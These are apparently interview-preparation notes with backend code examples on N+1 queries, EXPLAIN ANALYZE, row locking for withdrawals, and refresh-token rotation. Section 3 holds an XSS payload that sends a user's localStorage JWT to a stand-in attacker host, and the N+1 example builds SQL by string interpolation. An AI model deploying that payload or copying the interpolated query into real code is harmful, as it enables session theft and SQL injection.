# Practical Code Examples for Backend Concepts

This file contains concrete code snippets for the concepts discussed during the interview preparation session.

### 1. N+1 Query Problem & `EXPLAIN`

Imagine a `posts` table and a `users` table, where `posts.author_id` links to `users.id`.

**The "Bad" Code (N+1 Pattern):**

```python
# Fetch 10 posts (1st query)
posts = db.query("SELECT * FROM posts LIMIT 10") 

for post in posts:
    # For each post, fetch the author (N queries)
    author = db.query(f"SELECT name FROM users WHERE id = {post.author_id}") 
    print(f"Post: {post.title}, Author: {author.name}")
```

**Resulting SQL Log:**
```sql
SELECT * FROM posts LIMIT 10;
SELECT name FROM users WHERE id = 1;
SELECT name FROM users WHERE id = 5;
SELECT name FROM users WHERE id = 1;
-- ... 7 more queries
```

---

**The "Good" Code (using a `JOIN`):**

```python
# Fetch posts and authors in one go (1 query)
results = db.query("""
    SELECT posts.title, users.name 
    FROM posts 
    JOIN users ON posts.author_id = users.id 
    LIMIT 10;
""")

for row in results:
    print(f"Post: {row.title}, Author: {row.name}")
```

**Resulting SQL Log:**
```sql
SELECT posts.title, users.name FROM posts JOIN users ON posts.author_id = users.id LIMIT 10;
```

---

**Sample `EXPLAIN ANALYZE` Output:**

This is what you'd see when diagnosing a slow query.

**Bad (Sequential Scan):** The database has to read the entire `users` table.
```
-- QUERY: EXPLAIN ANALYZE SELECT * FROM users WHERE name = 'Alice';
-- (Assuming no index on 'name')

Seq Scan on users  (cost=0.00..18334.00 rows=1 width=34) (actual time=0.016..158.449 rows=1 loops=1)
  Filter: (name = 'Alice'::text)
  Rows Removed by Filter: 999999
Planning Time: 0.084 ms
Execution Time: 158.483 ms
```

**Good (Index Scan):** The database uses a B-tree index to find 'Alice' almost instantly.
```
-- QUERY: EXPLAIN ANALYZE SELECT * FROM users WHERE id = 123;
-- (Assuming a primary key index on 'id')

Index Scan using users_pkey on users  (cost=0.43..8.45 rows=1 width=34) (actual time=0.025..0.026 rows=1 loops=1)
  Index Cond: (id = 123)
Planning Time: 0.108 ms
Execution Time: 0.047 ms
```
*Key takeaway: `Index Scan` is fast. `Seq Scan` on a large table is slow.*

### 2. Safe Withdrawal with `SELECT FOR UPDATE`

This is a simplified SQL transaction for moving money.

```sql
BEGIN;

-- Step 1: Lock the user's balance row. No other transaction can touch this row until we're done.
-- Also, retrieve the current balance.
SELECT balance FROM accounts WHERE user_id = 123 FOR UPDATE;

-- Step 2: In our application code, check if balance >= withdrawal_amount.
-- If not, we can ROLLBACK and exit. Let's assume it is.

-- Step 3: Update the balance.
UPDATE accounts SET balance = balance - 50.00 WHERE user_id = 123;

-- Step 4: Record the transaction in a ledger for auditing.
INSERT INTO ledger (user_id, amount, type) VALUES (123, -50.00, 'withdrawal');

-- Step 5: Commit the transaction. All changes become permanent.
COMMIT;
```

### 3. XSS Payload for `localStorage` Theft

If a site stores a JWT in `localStorage` and has an XSS vulnerability (e.g., in a comments field), the attacker could inject this:

```html
<!-- Malicious comment content -->
<img src=x onerror="fetch('https://attacker.com/steal?token=' + localStorage.getItem('jwt'))">
```
When a user views this comment, their browser executes the JavaScript. It grabs the JWT from `localStorage` and sends it to the attacker's server.

### 4. Refresh Token Rotation Logic (Server-Side)

This is pseudocode for a `/refresh` endpoint.

```python
def refresh_token(request):
    # 1. Get the refresh token string from the HttpOnly cookie
    token_string = request.cookies.get('refresh_token')
    if not token_string:
        return "401 Unauthorized"

    # 2. Look up its hash in the database
    token_hash = sha256(token_string)
    token_record = db.query("SELECT * FROM refresh_tokens WHERE token_hash = ?", token_hash)

    if not token_record:
        # Token doesn't exist. Potentially stolen and already used.
        # Log this as a security event.
        return "401 Unauthorized"

    # 3. Check if it's been used (the core of rotation detection)
    if token_record.used == True:
        # THIS IS A CRITICAL SECURITY EVENT!
        # An old token was just re-used, which means the token family is compromised.
        # Delete all tokens for this user and force a global logout.
        db.execute("DELETE FROM refresh_tokens WHERE user_id = ?", token_record.user_id)
        log_security_alert("Refresh token re-use detected for user", token_record.user_id)
        return "401 Unauthorized"

    # 4. Mark the old token as used
    db.execute("UPDATE refresh_tokens SET used = TRUE WHERE id = ?", token_record.id)

    # 5. Issue new tokens
    new_access_token = create_jwt(user_id=token_record.user_id)
    new_refresh_token = generate_secure_random_string()
    
    # 6. Store the hash of the new refresh token
    db.execute(
        "INSERT INTO refresh_tokens (user_id, token_hash, expires_at) VALUES (?, ?, ?)",
        token_record.user_id, sha256(new_refresh_token), now() + 7_days
    )

    # 7. Send new tokens back to the client in cookies
    response.set_cookie('access_token', new_access_token, ...)
    response.set_cookie('refresh_token', new_refresh_token, httponly=True, ...)
    
    return response
```
